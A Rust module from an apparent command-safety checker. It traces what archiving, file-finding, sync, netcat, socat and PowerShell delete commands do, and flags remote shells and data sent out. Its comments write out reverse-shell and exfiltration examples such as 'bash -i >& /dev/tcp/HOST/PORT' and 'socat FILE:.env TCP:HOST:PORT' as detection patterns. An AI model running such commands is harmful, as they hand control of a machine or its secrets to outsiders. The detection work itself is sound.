//! What a command has another program or an object do: `tar --remove-files`, `fd x -x rm`,
//! `(gi x).Delete()`, `ncat -e sh HOST PORT`. It is judged like the plain command for it.
use super::*;

/// `nc -e /bin/sh HOST PORT`: whoever is at the other end types commands here.
const A_SHELL_FOR_OTHERS: &str = "let another computer run commands on this PC";
/// `nc -l 8080 < file`.
const TO_WHOEVER: &str = "send data to whoever connects to this PC";

/// The options of `fd` a value follows.
const FD_TAKES: &[&str] = &[
    "-E", "-t", "-d", "-c", "-j", "-S", "-o", "--exclude", "--type", "--max-depth", "--min-depth", "--exact-depth", "--color", "--threads", "--size", "--owner", "--changed-within", "--changed-before", "--path-separator",
    "--max-results", "--and", "--batch-size", "--ignore-file", "--format",
];

impl Look<'_> {
    /// What `p` does besides what its name says. `whole`: the command, for a question. What it
    /// lists, for a command that gets that through a pipe.
    pub(super) fn by_way_of(&mut self, p: &str, args: &[String], whole: &str, sh: Sh, depth: usize, downloads: &mut Vec<String>) -> Vec<String> {
        match p {
            "tar" | "zip" | "7z" | "7za" | "7zz" => self.archived(p, args),
            "fd" | "fdfind" => return self.fd(args, whole, sh, depth, downloads),
            "forfiles" => self.forfiles(args, depth),
            "rclone" => self.rclone(args),
            "nc" | "ncat" | "netcat" => self.at_the_other_end(&run_by_netcat(args), whole, depth),
            "socat" => self.socat(args, whole, depth),
            _ => {}
        }
        vec![]
    }

    /// `GIT_SSH_COMMAND="sh x" git fetch`, `export GIT_PAGER="sh x"`: what git starts by itself.
    pub(super) fn set_for_git<'a>(&mut self, words: impl Iterator<Item = &'a String>, depth: usize) {
        let place = self.pl.place();
        for (_, _, code) in words.filter_map(|w| assignment(w)).filter(|(name, ..)| starters::RUN_BY_GIT.contains(name)) {
            self.commands(code, Sh::Bash, depth + 1);
        }
        self.pl.back_to(&place);
    }

    /// Commands whose input and output belong to another computer.
    fn at_the_other_end(&mut self, codes: &[String], whole: &str, depth: usize) {
        if codes.iter().any(|c| is_a_shell(c)) {
            self.hit(Category::RunDownload, High, A_SHELL_FOR_OTHERS, whole);
        }
        codes.iter().for_each(|c| self.commands(c, Sh::Bash, depth + 1));
    }

    /// `bash -i >& /dev/tcp/HOST/PORT 0>&1`
    pub(super) fn shell_over_the_net(&mut self, seg: &Seg, whole: &str) {
        if let Some(to) = seg.outs.iter().chain(&seg.ins).chain(&seg.words).find(|f| unix::network_file(f).is_some()) {
            self.hit(Category::RunDownload, High, A_SHELL_FOR_OTHERS, &if whole.contains(to.as_str()) { whole.to_string() } else { format!("{whole} > {to}") });
        }
    }

    /// Whom `nc -w 3 HOST PORT` and `nc -l 8080` talk to.
    pub(super) fn netcat(&mut self, args: &[String], whole: &str, sending: Sending, quiet: bool) {
        let (mut words, mut listens, mut k) = (vec![], false, 0);
        while let Some(a) = args.get(k) {
            k += 1;
            match a.strip_prefix('-').filter(|flags| !flags.is_empty()) {
                Some("-exec" | "-sh-exec") => k += 1,
                Some(long) if long.starts_with('-') => listens |= long == "-listen",
                Some(flags) => {
                    listens |= flags.contains('l');
                    let runs = flags.ends_with('c') && args.get(k).is_some_and(|c| c.contains(' ') || is_a_shell(c));
                    k += usize::from(runs || flags.ends_with(['e', 'g', 'G', 'i', 'I', 'm', 'M', 'o', 'O', 'p', 'q', 's', 'T', 'V', 'w', 'W', 'x', 'X']));
                }
                None => words.push(a),
            }
        }
        // (`nc -l 8080`: that is a port and no computer.)
        match words.iter().find(|w| !listens || !w.bytes().all(|b| b.is_ascii_digit())) {
            Some(host) => self.site(host, sending, quiet),
            None if listens && sending != Sending::Nothing => self.hit(Category::Upload, Medium, TO_WHOEVER, whole),
            None if listens && !quiet => self.hit(Category::UnknownSite, Medium, "wait for other computers to connect to this PC", whole),
            None => {}
        }
    }

    /// `socat TCP:HOST:PORT EXEC:/bin/sh`, `socat FILE:.env TCP:HOST:PORT`: two ends, joined.
    fn socat(&mut self, args: &[String], whole: &str, depth: usize) {
        // `KIND:what,option,option`
        let ends: Vec<(String, &str)> = args.iter().filter(|a| !a.starts_with('-')).filter_map(|a| a.split_once(':')).map(|(kind, rest)| (kind.to_ascii_uppercase(), rest)).collect();
        let place = |rest: &'_ str| rest.split(',').next().unwrap_or(rest).to_string();
        let net = |kind: &str| ["TCP", "UDP", "SSL", "OPENSSL", "SCTP", "SOCKS", "PROXY"].iter().any(|n| kind.starts_with(n));
        let waits = |kind: &str| kind.contains("LISTEN") || kind.ends_with("-L") || kind.contains("RECV");
        let joined = ends.iter().any(|(kind, _)| net(kind));
        let codes: Vec<String> = ends.iter().filter(|(kind, _)| matches!(kind.as_str(), "EXEC" | "SYSTEM" | "SHELL")).map(|(_, rest)| place(rest)).collect();
        if joined { self.at_the_other_end(&codes, whole, depth) } else { codes.iter().for_each(|c| self.commands(c, Sh::Bash, depth + 1)) }
        // What is in the one goes to the other, and with `-u` only from the first to the second.
        let one_way = has(args, &["-u"]) && !args.iter().any(|a| a == "-U");
        let mut sends = false;
        for (k, (kind, rest)) in ends.iter().enumerate().filter(|(_, (kind, _))| matches!(kind.as_str(), "FILE" | "OPEN" | "GOPEN" | "CREATE")) {
            if kind == "CREATE" || (one_way && k > 0) || rest.split(',').skip(1).any(|o| ["creat", "trunc", "append", "wronly"].iter().any(|w| o.starts_with(w))) {
                self.write_path(&place(rest));
            } else {
                self.read_path(&place(rest));
                sends = true;
            }
        }
        for (kind, rest) in ends.iter().filter(|(kind, _)| net(kind)) {
            match waits(kind) {
                true if sends => self.hit(Category::Upload, Medium, TO_WHOEVER, whole),
                true => {}
                false => self.site(&place(rest), if sends { Sending::File } else { Sending::Nothing }, false),
            }
        }
    }

    /// `fd -e log . logs -x rm`: the command, for each of the files it finds. Without a command:
    /// what it lists.
    fn fd(&mut self, args: &[String], whole: &str, sh: Sh, depth: usize, downloads: &mut Vec<String>) -> Vec<String> {
        let runs = |a: &str| matches!(a, "--exec" | "--exec-batch") || a.strip_prefix('-').and_then(|a| a.strip_suffix(['x', 'X'])).is_some_and(|flags| flags.chars().all(|c| "HIusigFlLpa0q1".contains(c)));
        let (mut words, mut roots, mut names, mut codes): (Vec<&str>, Vec<&str>, Vec<String>, Vec<Vec<&str>>) = (vec![], vec![], vec![], vec![]);
        let (mut base, mut globs, mut k) = ("", false, 0);
        while let Some(a) = args.get(k).map(String::as_str) {
            k += 1;
            let (name, value) = a.split_once('=').map_or((a, None), |(n, v)| (n, Some(v)));
            if runs(name) {
                let len = args[k..].iter().take_while(|a| *a != ";").count();
                codes.push(value.into_iter().chain(args[k..k + len].iter().map(String::as_str)).collect());
                k += len + 1;
                continue;
            }
            let mut next = || {
                k += usize::from(value.is_none());
                value.or_else(|| args.get(k - 1).map(String::as_str)).unwrap_or("")
            };
            match name {
                "-e" | "--extension" => names.push(format!("*.{}", next().trim_start_matches('.'))),
                "--search-path" => roots.push(next()),
                "--base-directory" => base = next(),
                "-g" | "--glob" => globs = true,
                _ if FD_TAKES.contains(&name) => {
                    next();
                }
                _ if a.starts_with("-e") => names.push(format!("*.{}", &a[2..])),
                _ if a.starts_with('-') && a.len() > 1 => {}
                _ => words.push(a),
            }
        }
        if names.is_empty() {
            names.push(name_like(words.first().copied().unwrap_or("."), globs));
        }
        roots.extend(words.iter().skip(1));
        // (A long folder in front of very many.)
        if !self.vars.spend(base.len() * roots.len()) {
            roots.clear();
        }
        let roots: Vec<String> = if roots.is_empty() { vec![under(base, ".")] } else { roots.iter().map(|r| under(base, r)).collect() };
        let targets = in_each(&roots.iter().map(String::as_str).collect::<Vec<_>>(), &names.iter().map(String::as_str).collect::<Vec<_>>());
        if codes.is_empty() {
            // (Those of the project stay what they are: only known when it runs.)
            let elsewhere = |r: &String| self.norm(r).is_some_and(|f| is_absolute(&f) && !self.pl.in_project(&f) && !self.pl.temp(&f));
            return if roots.iter().any(elsewhere) { targets.into_iter().chain(["$(fd)".to_string()]).collect() } else { vec![] };
        }
        let from = self.found.deletes.here();
        'all: for code in &codes {
            let text: usize = code.iter().map(|a| a.len() + 1).sum();
            let named = code.iter().any(|a| ["{}", "{.}", "{/}", "{//}", "{/.}"].iter().any(|p| a.contains(p)));
            for t in &targets {
                if !self.vars.spend(text + (code.len() + 1) * t.len()) {
                    self.hit(Category::Disguised, Medium, "run a command that is too long to check to the end", whole);
                    break 'all;
                }
                let folder = t.rsplit_once('/').map_or(".", |(dir, _)| dir);
                let fill = |a: &&str| ["{}", "{.}", "{/}", "{/.}"].iter().fold(a.replace("{//}", folder), |a, p| a.replace(p, t));
                let words = code.iter().map(fill).chain((!named).then(|| t.clone())).collect();
                self.segment(&Seg { words, ..Default::default() }, sh, depth + 1, None, None, downloads);
            }
        }
        // It looks in every folder below, but not at hidden files and those git ignores.
        self.found.deletes.mark_since(from, |t| (t.deep, t.at_most) = (true, true));
        vec![]
    }

    /// `forfiles /p x /m *.log /d -30 /c "cmd /c del @path"`
    fn forfiles(&mut self, args: &[String], depth: usize) {
        let at = |name: &str| args.iter().position(|a| a.strip_prefix(['/', '-']).is_some_and(|n| n.eq_ignore_ascii_case(name)));
        let value = |name: &str| at(name).and_then(|k| args.get(k + 1)).map(String::as_str);
        let Some(code) = value("c") else { return };
        let (folder, mask) = (value("p").unwrap_or("."), value("m").unwrap_or("*"));
        // (It puts the names in quotes itself; `0x22` is a quote.)
        let file = format!("\"{}\\{mask}\"", folder.trim_end_matches(['/', '\\', '"']));
        let code = code.replace("0x22", "");
        let mut parts = code.split('@');
        let mut line = parts.next().unwrap_or_default().to_string();
        for part in parts {
            let name = ["path", "relpath", "file", "fname"].iter().find(|n| part.get(..n.len()).is_some_and(|p| p.eq_ignore_ascii_case(n)));
            if !self.vars.spend(file.len()) {
                break;
            }
            match name {
                Some(name) => line.extend([file.as_str(), &part[name.len()..]]),
                None => line.extend(["@", part]),
            }
        }
        let from = self.found.deletes.here();
        self.commands(&line, Sh::Cmd, depth + 1);
        let (deep, picks) = (at("s").is_some(), at("d").is_some());
        self.found.deletes.mark_since(from, |t| (t.deep, t.at_most) = (t.deep | deep, t.at_most | picks));
    }

    /// What `tar --remove-files`, `zip -m` and `7z -sdel` delete once it is in the archive.
    fn archived(&mut self, p: &str, args: &[String]) {
        const NAMES: &[&str] = &["file", "exclude", "exclude-from", "files-from", "transform", "xform", "listed-incremental", "use-compress-program", "owner", "group", "mode", "mtime"];
        match p {
            "tar" if args.iter().any(|a| a == "--remove-files") => {
                let (mut folder, mut k) = (String::new(), 0);
                while let Some(a) = args.get(k) {
                    // `-cf x`, and without the sign at the very beginning: `cf x`.
                    let short = !a.starts_with("--") && (a.starts_with('-') || k == 0);
                    k += 1;
                    if short || a.starts_with("--") {
                        let to = a.strip_prefix("--directory=").or_else(|| a.strip_prefix("-C").filter(|dir| !dir.is_empty()));
                        let moves = a == "--directory" || (short && a.ends_with('C'));
                        let takes = moves || a.strip_prefix("--").is_some_and(|n| NAMES.contains(&n)) || (short && (a.ends_with(['f', 'T', 'X', 'b', 'g', 'I', 'K', 'N', 'V', 'H', 'L', 'F']) || (k == 1 && a.contains('f'))));
                        if let Some(to) = to.or_else(|| args.get(k).filter(|_| moves).map(String::as_str)).filter(|to| self.vars.spend(folder.len() + to.len())) {
                            folder = under(&folder, to);
                        }
                        k += usize::from(takes);
                    } else if self.vars.spend(folder.len() + a.len()) {
                        self.delete_path(&under(&folder, a), true);
                    }
                }
            }
            "zip" if args.iter().any(|a| a == "--move" || a.strip_prefix('-').is_some_and(|l| l.contains('m') && l.chars().all(|c| c.is_ascii_alphanumeric()))) => {
                let files = args.iter().take_while(|a| !matches!(a.as_str(), "-x" | "-i" | "--exclude" | "--include"));
                let takes = |a: &str| matches!(a, "-P" | "-b" | "-t" | "-tt" | "-n" | "-s" | "-O" | "--password" | "--temp-path" | "--suffixes" | "--split-size" | "--out");
                let mut skip = false;
                // The archive itself comes first.
                for file in files.filter(|a| !std::mem::replace(&mut skip, takes(a)) && !a.starts_with('-')).skip(1) {
                    self.delete_path(file, true);
                }
            }
            "7z" | "7za" | "7zz" if args.iter().any(|a| a.eq_ignore_ascii_case("-sdel")) => args.iter().filter(|a| !a.starts_with('-')).skip(2).for_each(|f| self.delete_path(f, true)),
            _ => {}
        }
    }

    /// `rclone purge ~/x`: folders of this PC. (What it deletes elsewhere: `publish.rs`.)
    fn rclone(&mut self, args: &[String]) {
        let Some(k) = args.iter().position(|a| matches!(a.as_str(), "purge" | "delete" | "deletefile" | "rmdirs" | "sync")) else { return };
        if has(args, &["--dry-run"]) || args.iter().any(|a| a == "-n") {
            return;
        }
        let there = |o: &str| o.starts_with(':') || o.split_once(':').is_some_and(|(h, _)| h.len() > 1 && !h.contains(['/', '\\']));
        let words = (k + 1..args.len()).filter(|n| !args[*n].starts_with('-'));
        // `--min-age 1d ~/x`: a word behind an option can be its value, unless it is the only one.
        let (values, places): (Vec<usize>, Vec<usize>) = words.partition(|n| args[n - 1].starts_with("--") && !args[n - 1].contains('='));
        let places = if places.is_empty() { values } else { places };
        if args[k] != "sync" {
            return places.iter().map(|n| &args[*n]).filter(|o| !there(o)).for_each(|folder| self.delete_path(folder, true));
        }
        if let Some(to) = places.last().map(|n| &args[*n]).filter(|to| !there(to)) {
            // Only what the source does not have goes: at most all of it.
            let from = self.found.deletes.here();
            self.delete_path(&format!("{}/*", to.trim_end_matches(['/', '\\'])), true);
            self.found.deletes.mark_since(from, |t| t.at_most = true);
        }
    }

    /// `python -m http.server --directory ~`: a folder with the person's own files, for everybody
    /// in the network. `args`: behind the name of the module.
    pub(super) fn serves(&mut self, args: &[String], whole: &str) {
        let value = |names: &[&str]| value_of(args, names).or_else(|| args.iter().find_map(|a| a.split_once('=').filter(|(n, _)| names.contains(n)).map(|(_, v)| v)));
        let only_here = value(&["-b", "--bind"]).is_some_and(|b| matches!(b, "127.0.0.1" | "localhost" | "::1"));
        let folder = value(&["-d", "--directory"]).unwrap_or(".");
        if !only_here && self.norm(folder).is_some_and(|f| self.pl.precious(&f).is_some() || self.pl.secret(&f, true).is_some()) {
            self.hit(Category::System, Medium, SHARES, whole);
        }
    }

    /// `[IO.Directory]::Delete("x", $true)`, `[IO.File]::Delete("x")`. `call`: in small letters.
    pub(super) fn dotnet_delete(&mut self, call: &str, args: &[String]) {
        let folder = call.ends_with("io.directory]::delete") || call.ends_with("filesystem]::deletedirectory");
        if folder || call.ends_with("io.file]::delete") || call.ends_with("filesystem]::deletefile") {
            // (Behind a bracket the rest of its words comes alone: `Delete((gi x), $true)`.)
            let file = args.first().filter(|a| !["$true", "$false"].contains(&a.to_ascii_lowercase().as_str()));
            let files = file.map(|a| self.vars.fill(a, Sh::Ps)).unwrap_or_default();
            files.iter().for_each(|f| self.delete_path(f, folder));
        }
    }

    /// `(gi x).Delete()`, `gci x | % { $_.Delete() }`: the files an object of PowerShell stands
    /// for: what the command in front of it lists, or what the variable holds.
    pub(super) fn deleted_as_object(&mut self, seg: &Seg) {
        let Some((object, _)) = seg.words.first().filter(|_| seg.opens).and_then(|w| w.rsplit_once('.')).filter(|(_, method)| method.eq_ignore_ascii_case("delete")) else { return };
        let files = match object {
            "" => self.names.clone(),
            o if o.starts_with('$') => self.filled(o),
            _ => return,
        };
        // (A row of a table and a task have a `Delete` of their own: only what is known to be a file.)
        let files: Vec<&String> = files.iter().filter(|f| *f != object && self.norm(f).is_some()).collect();
        self.deleted_from_a_list(&files);
    }

    /// `Write-Host (gi x).Delete()`, `return $p.Kill()`: what is called on an object among the words
    /// of another command. `listed`: what the commands in brackets list. True: it ends a program.
    pub(super) fn called_on_an_object(&mut self, seg: &Seg, listed: &HashMap<usize, Vec<String>>) -> bool {
        let mut ends = false;
        for (k, w) in seg.words.iter().enumerate().skip(1) {
            if !w.starts_with(['$', '[']) || seg.marks.get(k).is_some_and(|m| m.text) {
                continue;
            }
            let lower = w.to_ascii_lowercase();
            ends |= [".kill(", ".terminate(", ".closemainwindow("].iter().any(|m| lower.contains(m));
            let Some(object) = lower.find(".delete(").map(|at| &w[..at]) else { continue };
            let files = match seg.brackets.iter().find(|(n, text, _)| *n == k && object.starts_with(text.as_str())) {
                Some((_, _, by)) => listed.get(by).cloned().unwrap_or_default(),
                None => self.filled(object),
            };
            let files: Vec<&String> = files.iter().filter(|f| f.as_str() != object && self.norm(f).is_some()).collect();
            self.deleted_from_a_list(&files);
        }
        ends
    }

    /// The files are deleted one by one, and something may still pick among them.
    pub(super) fn deleted_from_a_list(&mut self, files: &[&String]) {
        let from = self.found.deletes.here();
        // (The object knows where its file is.)
        self.seen.now.makes = super::listed::Makes::Whole;
        files.iter().for_each(|f| self.delete_path(f, true));
        self.found.deletes.mark_since(from, |t| t.at_most = true);
    }
}

/// What `nc -e /bin/sh HOST PORT`, `ncat --sh-exec 'x' HOST PORT` run for whoever is at the other end.
fn run_by_netcat(args: &[String]) -> Vec<String> {
    // (Another `nc` has `-c` for an encrypted connection.)
    let shell = |c: &String| c.contains(' ') || is_a_shell(c);
    let code = |k: usize| {
        let (a, next) = (args[k].as_str(), args.get(k + 1).cloned());
        match a.split_once('=') {
            Some(("--exec" | "--sh-exec", code)) => Some(code.to_string()),
            _ if matches!(a, "--exec" | "--sh-exec") => next,
            _ if a.starts_with("--") || !a.starts_with('-') => None,
            _ if a.ends_with('e') => next,
            _ if a.ends_with('c') => next.filter(shell),
            _ => a.strip_prefix("-e").or_else(|| a.strip_prefix("-c")).map(str::to_string).filter(shell),
        }
    };
    (0..args.len()).filter_map(code).collect()
}

/// Whether a command is a shell that runs what it is sent: `/bin/bash -i`. (`bash x.sh` runs that.)
fn is_a_shell(code: &str) -> bool {
    let words: Vec<&str> = code.split_whitespace().map(|w| w.trim_matches(['"', '\''])).collect();
    let shell = |w: &&str| {
        let p = program(w);
        SHELLS.contains(&p.as_str()) || matches!(p.as_str(), "cmd" | "powershell" | "pwsh" | "ash" | "python" | "python3" | "perl" | "ruby" | "node")
    };
    // `sh -c "exec sh"`: the last one counts.
    let mut rest = words.as_slice();
    while let Some(k) = rest.iter().position(shell) {
        let (first, options) = (rest[k], &rest[k + 1..]);
        let Some(c) = options.iter().position(|w| *w == "-c") else {
            return options.iter().all(|w| w.starts_with(['-', '2', '0', '>', '<', '&']) || (program(first) == "cmd" && w.starts_with('/')));
        };
        rest = &options[c + 1..];
    }
    false
}

/// `x` as seen from the folder `dir`.
fn under(dir: &str, x: &str) -> String {
    if dir.is_empty() || x.starts_with(['/', '~', '$', '%', '\\']) || x.get(1..2) == Some(":") { x.to_string() } else { format!("{}/{x}", dir.trim_end_matches(['/', '\\'])) }
}

/// The names a pattern of `fd` takes, as a pattern of the shell. (What is more than letters in it
/// takes some of the names, and which is not worked out.)
fn name_like(pattern: &str, glob: bool) -> String {
    let (from, to) = (pattern.starts_with('^'), pattern.ends_with('$'));
    let plain = pattern.trim_start_matches('^').trim_end_matches('$').replace("\\.", ".");
    match pattern {
        "" | "." | ".*" | "*" => "*".to_string(),
        // It takes `x__pycache__`, too, but that is not what anybody has.
        name if crate::deletes::rebuilt_folder(name, false) => name.to_string(),
        _ if glob => pattern.to_string(),
        _ if !plain.is_empty() && plain.chars().all(|c| c.is_alphanumeric() || matches!(c, '.' | '_' | '-' | ' ')) => format!("{}{plain}{}", if from { "" } else { "*" }, if to { "" } else { "*" }),
        _ => "?*".to_string(),
    }
}
